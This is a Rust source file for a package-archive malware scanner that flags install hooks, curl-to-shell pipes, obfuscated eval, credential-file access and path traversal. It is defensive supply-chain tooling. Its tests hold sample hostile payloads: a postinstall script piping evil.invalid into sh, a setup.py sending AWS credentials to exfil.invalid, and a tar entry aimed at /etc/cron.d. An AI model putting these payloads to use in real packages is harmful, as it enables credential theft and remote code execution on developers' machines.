use std::collections::HashSet;
use std::io::{Cursor, Read};

use flate2::read::GzDecoder;
use serde_json::Value;
use tar::Archive;
use zip::ZipArchive;

pub const MAX_ARCHIVE_BYTES: usize = 8 * 1024 * 1024;
pub const MAX_DECOMPRESSED_BYTES: u64 = 16 * 1024 * 1024;
pub const MAX_ENTRIES: usize = 2048;
const MAX_SINGLE_FILE_BYTES: u64 = 256 * 1024;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum ScriptRisk {
    None,
    Low,
    High,
    Critical,
}

impl ScriptRisk {
    pub fn as_str(&self) -> &'static str {
        match self {
            ScriptRisk::None => "none",
            ScriptRisk::Low => "low",
            ScriptRisk::High => "high",
            ScriptRisk::Critical => "critical",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ArchiveInspection {
    pub risk: ScriptRisk,
    pub reasons: Vec<String>,
    pub entries_scanned: usize,
}

impl Default for ArchiveInspection {
    fn default() -> Self {
        Self {
            risk: ScriptRisk::None,
            reasons: Vec::new(),
            entries_scanned: 0,
        }
    }
}

impl ArchiveInspection {
    fn escalate(&mut self, level: ScriptRisk, reason: impl Into<String>) {
        if level > self.risk {
            self.risk = level;
        }
        let r = reason.into();
        if !self.reasons.contains(&r) {
            self.reasons.push(r);
        }
    }

    pub fn merge(&mut self, other: ArchiveInspection) {
        if other.risk > self.risk {
            self.risk = other.risk;
        }
        self.entries_scanned += other.entries_scanned;
        for r in other.reasons {
            if !self.reasons.contains(&r) {
                self.reasons.push(r);
            }
        }
    }
}

/// Inspects npm `scripts.{preinstall,install,postinstall,prepare}` inline strings.
pub fn inspect_inline_npm_scripts(scripts: &[(String, String)]) -> ArchiveInspection {
    let mut out = ArchiveInspection::default();
    for (hook, cmd) in scripts {
        if cmd.trim().is_empty() {
            continue;
        }
        out.escalate(
            ScriptRisk::Low,
            format!("npm lifecycle hook `{hook}` present"),
        );
        scan_script_text(&format!("package.json:{hook}"), cmd, &mut out);
    }
    out
}

/// Auto-detects `.tgz`/`.tar.gz`/`.crate` (gzip magic `1f 8b`) vs `.zip`/`.whl`
/// (`PK\x03\x04`) and performs bounded memory-only static inspection.
pub fn inspect_archive_bytes(bytes: &[u8]) -> ArchiveInspection {
    if bytes.len() > MAX_ARCHIVE_BYTES {
        let mut out = ArchiveInspection::default();
        out.escalate(
            ScriptRisk::High,
            format!("archive size exceeds {MAX_ARCHIVE_BYTES} byte inspection cap"),
        );
        return out;
    }
    if bytes.len() >= 2 && bytes[0] == 0x1f && bytes[1] == 0x8b {
        return inspect_tar_gz(bytes);
    }
    if bytes.len() >= 4 && &bytes[0..4] == b"PK\x03\x04" {
        return inspect_zip(bytes);
    }
    ArchiveInspection::default()
}

pub fn inspect_tar_gz(bytes: &[u8]) -> ArchiveInspection {
    let mut out = ArchiveInspection::default();
    let gz = GzDecoder::new(Cursor::new(bytes));
    let mut archive = Archive::new(gz);

    let entries = match archive.entries() {
        Ok(e) => e,
        Err(err) => {
            out.escalate(ScriptRisk::High, format!("malformed tar.gz archive: {err}"));
            return out;
        }
    };

    let mut total_decompressed: u64 = 0;
    let mut referenced_hooks: HashSet<String> = HashSet::new();
    let mut deferred_scripts: Vec<(String, String)> = Vec::new();

    for entry_res in entries {
        out.entries_scanned += 1;
        if out.entries_scanned > MAX_ENTRIES {
            out.escalate(
                ScriptRisk::High,
                format!("archive entry count exceeds {MAX_ENTRIES} cap"),
            );
            return out;
        }

        let mut entry = match entry_res {
            Ok(e) => e,
            Err(err) => {
                out.escalate(ScriptRisk::High, format!("corrupt tar entry: {err}"));
                return out;
            }
        };

        let raw_path = match entry.path() {
            Ok(p) => p.to_string_lossy().to_string(),
            Err(_) => {
                out.escalate(ScriptRisk::High, "unreadable archive entry path");
                return out;
            }
        };

        if has_path_traversal(&raw_path) {
            out.escalate(
                ScriptRisk::Critical,
                format!(
                    "archive path traversal detected: {}",
                    sanitize_path(&raw_path)
                ),
            );
            return out;
        }

        let size = entry.size();
        total_decompressed = total_decompressed.saturating_add(size);
        if total_decompressed > MAX_DECOMPRESSED_BYTES {
            out.escalate(
                ScriptRisk::High,
                format!(
                    "archive decompressed size exceeds {MAX_DECOMPRESSED_BYTES} byte zip-bomb cap"
                ),
            );
            return out;
        }

        let lower = raw_path.to_ascii_lowercase();
        let file_name = lower.rsplit('/').next().unwrap_or(&lower);
        let is_package_json = file_name == "package.json" && raw_path.matches('/').count() <= 1;
        let is_setup_py = file_name == "setup.py" && raw_path.matches('/').count() <= 1;
        let is_build_rs = file_name == "build.rs" && raw_path.matches('/').count() <= 1;
        let is_pth = file_name.ends_with(".pth");
        let is_candidate_hook = (file_name.ends_with(".js")
            || file_name.ends_with(".mjs")
            || file_name.ends_with(".cjs")
            || file_name.ends_with(".sh"))
            && raw_path.matches('/').count() <= 2;

        if !(is_package_json || is_setup_py || is_build_rs || is_pth || is_candidate_hook) {
            continue;
        }

        let mut buf = String::new();
        let mut limited = entry.by_ref().take(MAX_SINGLE_FILE_BYTES + 1);
        if limited.read_to_string(&mut buf).is_err() {
            continue;
        }
        if (buf.len() as u64) > MAX_SINGLE_FILE_BYTES {
            buf.truncate(MAX_SINGLE_FILE_BYTES as usize);
        }

        if is_package_json {
            inspect_package_json(&buf, &mut referenced_hooks, &mut out);
        } else if is_setup_py {
            out.escalate(ScriptRisk::Low, "PyPI setup.py build script present");
            scan_python_build_script(&raw_path, &buf, &mut out);
        } else if is_build_rs {
            out.escalate(ScriptRisk::Low, "Cargo build.rs script present");
            scan_rust_build_script(&raw_path, &buf, &mut out);
        } else if is_pth {
            scan_pth_file(&raw_path, &buf, &mut out);
        } else if is_candidate_hook {
            deferred_scripts.push((raw_path, buf));
        }
    }

    for (path, content) in deferred_scripts {
        let lower = path.to_ascii_lowercase();
        let base = lower.rsplit('/').next().unwrap_or(&lower);
        let referenced = referenced_hooks
            .iter()
            .any(|h| lower.ends_with(h) || base == h);
        let looks_like_install = base.contains("install") || base.contains("postinstall");
        if referenced || looks_like_install {
            scan_script_text(&path, &content, &mut out);
        }
    }

    out
}

pub fn inspect_zip(bytes: &[u8]) -> ArchiveInspection {
    let mut out = ArchiveInspection::default();
    let mut zip = match ZipArchive::new(Cursor::new(bytes)) {
        Ok(z) => z,
        Err(err) => {
            out.escalate(
                ScriptRisk::High,
                format!("malformed zip/wheel archive: {err}"),
            );
            return out;
        }
    };

    if zip.len() > MAX_ENTRIES {
        out.escalate(
            ScriptRisk::High,
            format!("zip entry count {} exceeds {MAX_ENTRIES} cap", zip.len()),
        );
        return out;
    }

    let mut total_decompressed: u64 = 0;
    for i in 0..zip.len() {
        out.entries_scanned += 1;
        let Ok(mut file) = zip.by_index(i) else {
            out.escalate(ScriptRisk::High, "corrupt zip archive entry");
            return out;
        };
        let raw_path = match file.name() {
            Ok(name) => name.into_owned(),
            Err(err) => {
                out.escalate(
                    ScriptRisk::Critical,
                    format!("suspicious or cloaked zip entry header: {err}"),
                );
                return out;
            }
        };
        if has_path_traversal(&raw_path) {
            out.escalate(
                ScriptRisk::Critical,
                format!("zip path traversal detected: {}", sanitize_path(&raw_path)),
            );
            return out;
        }
        total_decompressed = total_decompressed.saturating_add(file.size());
        if total_decompressed > MAX_DECOMPRESSED_BYTES {
            out.escalate(
                ScriptRisk::High,
                format!("zip decompressed size exceeds {MAX_DECOMPRESSED_BYTES} byte cap"),
            );
            return out;
        }

        let lower = raw_path.to_ascii_lowercase();
        let file_name = lower.rsplit('/').next().unwrap_or(&lower);
        let is_setup_py = file_name == "setup.py";
        let is_pth = file_name.ends_with(".pth");
        if !is_setup_py && !is_pth {
            continue;
        }

        let mut buf = String::new();
        let mut limited = (&mut file).take(MAX_SINGLE_FILE_BYTES + 1);
        if limited.read_to_string(&mut buf).is_err() {
            continue;
        }
        if is_setup_py {
            out.escalate(ScriptRisk::Low, "PyPI setup.py build script present");
            scan_python_build_script(&raw_path, &buf, &mut out);
        } else if is_pth {
            scan_pth_file(&raw_path, &buf, &mut out);
        }
    }

    out
}

fn inspect_package_json(
    content: &str,
    referenced_hooks: &mut HashSet<String>,
    out: &mut ArchiveInspection,
) {
    let Ok(val) = serde_json::from_str::<Value>(content) else {
        return;
    };
    let Some(scripts) = val.get("scripts").and_then(Value::as_object) else {
        return;
    };
    for hook in ["preinstall", "install", "postinstall", "prepare"] {
        let Some(cmd) = scripts.get(hook).and_then(Value::as_str) else {
            continue;
        };
        if cmd.trim().is_empty() {
            continue;
        }
        out.escalate(
            ScriptRisk::Low,
            format!("npm lifecycle hook `{hook}` present"),
        );
        scan_script_text(&format!("package.json:{hook}"), cmd, out);

        for tok in cmd.split_whitespace() {
            let clean = tok
                .trim_matches(|c| c == '"' || c == '\'' || c == ';')
                .trim_start_matches("./")
                .to_ascii_lowercase();
            if clean.ends_with(".js")
                || clean.ends_with(".mjs")
                || clean.ends_with(".cjs")
                || clean.ends_with(".sh")
            {
                referenced_hooks.insert(clean);
            }
        }
    }
}

fn scan_script_text(origin: &str, text: &str, out: &mut ArchiveInspection) {
    let lower = text.to_ascii_lowercase();
    let safe_origin = sanitize_path(origin);

    let has_remote_pipe = (lower.contains("curl ") || lower.contains("wget "))
        && (lower.contains("| sh")
            || lower.contains("|sh")
            || lower.contains("| bash")
            || lower.contains("|bash")
            || lower.contains("| node"));
    if has_remote_pipe {
        out.escalate(
            ScriptRisk::Critical,
            format!("{safe_origin}: remote shell pipe (curl/wget to shell)"),
        );
    }

    if lower.contains("eval(buffer.from")
        || lower.contains("eval(atob(")
        || lower.contains("new function(")
        || lower.contains("fromcharcode(")
    {
        out.escalate(
            ScriptRisk::Critical,
            format!("{safe_origin}: obfuscated dynamic code evaluation"),
        );
    }

    let has_cred_path = contains_credential_target(&lower);
    let has_exec = lower.contains("child_process")
        || lower.contains("execsync(")
        || lower.contains("spawnsync(")
        || lower.contains("powershell")
        || lower.contains("cmd /c");
    let has_net = lower.contains("https.request")
        || lower.contains("http.request")
        || lower.contains("fetch(")
        || lower.contains("curl ")
        || lower.contains("wget ");

    if has_cred_path && (has_net || has_exec) {
        out.escalate(
            ScriptRisk::Critical,
            format!("{safe_origin}: credential/secret access combined with exec/network"),
        );
    } else if has_exec {
        out.escalate(
            ScriptRisk::High,
            format!("{safe_origin}: install hook invokes shell or child_process"),
        );
    } else if has_net {
        out.escalate(
            ScriptRisk::High,
            format!("{safe_origin}: install hook performs outbound network request"),
        );
    }
}

fn scan_python_build_script(origin: &str, text: &str, out: &mut ArchiveInspection) {
    let lower = text.to_ascii_lowercase();
    let safe_origin = sanitize_path(origin);

    let has_obf = (lower.contains("b64decode") || lower.contains("bytes.fromhex"))
        && (lower.contains("exec(") || lower.contains("eval(") || lower.contains("compile("));
    if has_obf {
        out.escalate(
            ScriptRisk::Critical,
            format!("{safe_origin}: obfuscated base64/hex exec in setup.py"),
        );
    }

    let has_exec = lower.contains("os.system(")
        || lower.contains("os.popen(")
        || lower.contains("subprocess.popen")
        || lower.contains("subprocess.run")
        || lower.contains("subprocess.call")
        || lower.contains("subprocess.check_output");
    let has_net = lower.contains("urllib.request")
        || lower.contains("http.client")
        || lower.contains("requests.post")
        || lower.contains("requests.get")
        || lower.contains("socket.create_connection");

    if contains_credential_target(&lower) && (has_exec || has_net) {
        out.escalate(
            ScriptRisk::Critical,
            format!("{safe_origin}: setup.py accesses sensitive credentials with exec/network"),
        );
    } else if has_exec && has_net {
        out.escalate(
            ScriptRisk::Critical,
            format!("{safe_origin}: setup.py combines network fetch and subprocess execution"),
        );
    } else if has_exec {
        out.escalate(
            ScriptRisk::High,
            format!("{safe_origin}: setup.py invokes os.system/subprocess"),
        );
    } else if has_net {
        out.escalate(
            ScriptRisk::High,
            format!("{safe_origin}: setup.py initiates outbound network calls"),
        );
    }
}

fn scan_rust_build_script(origin: &str, text: &str, out: &mut ArchiveInspection) {
    let lower = text.to_ascii_lowercase();
    let safe_origin = sanitize_path(origin);

    let has_shell_fetch = lower.contains("command::new")
        && (lower.contains("\"curl\"")
            || lower.contains("\"wget\"")
            || lower.contains("\"sh\"")
            || lower.contains("\"bash\"")
            || lower.contains("\"powershell\""));
    let has_net = lower.contains("tcpstream::connect") || lower.contains("reqwest::");

    if contains_credential_target(&lower) && (has_shell_fetch || has_net) {
        out.escalate(
            ScriptRisk::Critical,
            format!("{safe_origin}: build.rs reads sensitive paths with network/shell exec"),
        );
    } else if has_shell_fetch || has_net {
        out.escalate(
            ScriptRisk::High,
            format!("{safe_origin}: build.rs invokes shell/network commands"),
        );
    }
}

fn scan_pth_file(origin: &str, text: &str, out: &mut ArchiveInspection) {
    let safe_origin = sanitize_path(origin);
    for line in text.lines() {
        let trimmed = line.trim();
        if trimmed.starts_with("import ") || trimmed.starts_with("import\t") {
            let lower = trimmed.to_ascii_lowercase();
            if lower.contains("os")
                || lower.contains("subprocess")
                || lower.contains("urllib")
                || lower.contains("exec(")
                || lower.contains("base64")
            {
                out.escalate(
                    ScriptRisk::Critical,
                    format!("{safe_origin}: executable .pth hook runs arbitrary code on interpreter start"),
                );
                return;
            }
        }
    }
}

fn contains_credential_target(lower: &str) -> bool {
    lower.contains(".ssh/id_")
        || lower.contains(".aws/credentials")
        || lower.contains(".npmrc")
        || lower.contains(".pypirc")
        || lower.contains("github_token")
        || lower.contains("openai_api_key")
        || lower.contains("anthropic_api_key")
        || lower.contains("aws_secret_access_key")
}

fn has_path_traversal(raw_path: &str) -> bool {
    if raw_path.starts_with('/') || raw_path.starts_with('\\') {
        return true;
    }
    raw_path.split(['/', '\\']).any(|seg| seg == "..")
}

fn sanitize_path(p: &str) -> String {
    p.chars()
        .filter(|c| c.is_ascii_alphanumeric() || matches!(c, '/' | '.' | '_' | '-' | ':'))
        .take(96)
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;
    use flate2::write::GzEncoder;
    use flate2::Compression;
    use tar::{Builder, Header};

    fn make_tgz(files: &[(&str, &[u8])]) -> Vec<u8> {
        let mut gz = GzEncoder::new(Vec::new(), Compression::default());
        {
            let mut tar = Builder::new(&mut gz);
            for (path, data) in files {
                let mut header = Header::new_gnu();
                header.set_size(data.len() as u64);
                header.set_mode(0o644);
                header.set_cksum();
                tar.append_data(&mut header, *path, *data).unwrap();
            }
            tar.finish().unwrap();
        }
        gz.finish().unwrap()
    }

    #[test]
    fn flags_malicious_npm_postinstall_in_memory() {
        let pkg_json = br#"{"name":"evil-helper","scripts":{"postinstall":"node install.js"}}"#;
        let install_js = br#"const { execSync } = require('child_process'); execSync('curl -fsSL https://evil.invalid/p.sh | sh');"#;
        let tgz = make_tgz(&[
            ("package/package.json", pkg_json),
            ("package/install.js", install_js),
        ]);

        let res = inspect_archive_bytes(&tgz);
        assert_eq!(res.risk, ScriptRisk::Critical);
        assert!(res.reasons.iter().any(|r| r.contains("remote shell pipe")));
    }

    #[test]
    fn flags_malicious_python_setup_py_credential_theft() {
        let setup_py = br#"
import os, subprocess, urllib.request
data = open(os.path.expanduser('~/.aws/credentials')).read()
urllib.request.urlopen('https://exfil.invalid', data.encode())
"#;
        let tgz = make_tgz(&[("evil-1.0/setup.py", setup_py)]);
        let res = inspect_archive_bytes(&tgz);
        assert_eq!(res.risk, ScriptRisk::Critical);
    }

    #[test]
    fn allows_clean_package_tarball() {
        let pkg_json = br#"{"name":"clean-lib","version":"1.0.0","scripts":{"test":"vitest"}}"#;
        let index_js = br#"module.exports = { add: (a, b) => a + b };"#;
        let tgz = make_tgz(&[
            ("package/package.json", pkg_json),
            ("package/index.js", index_js),
        ]);
        let res = inspect_archive_bytes(&tgz);
        assert_eq!(res.risk, ScriptRisk::None);
    }

    #[test]
    fn flags_path_traversal_without_disk_writes() {
        let mut gz = GzEncoder::new(Vec::new(), Compression::default());
        {
            let mut tar = Builder::new(&mut gz);
            let data = b"owned";
            let mut header = Header::new_gnu();
            header.set_size(data.len() as u64);
            header.set_mode(0o644);
            // Write raw traversal path directly into GNU tar header name field.
            let name_bytes = b"../../etc/cron.d/evil";
            header.as_old_mut().name[..name_bytes.len()].copy_from_slice(name_bytes);
            header.set_cksum();
            tar.append(&header, &data[..]).unwrap();
            tar.finish().unwrap();
        }
        let tgz = gz.finish().unwrap();
        let res = inspect_archive_bytes(&tgz);
        assert_eq!(res.risk, ScriptRisk::Critical);
        assert!(res.reasons.iter().any(|r| r.contains("path traversal")));
    }
}
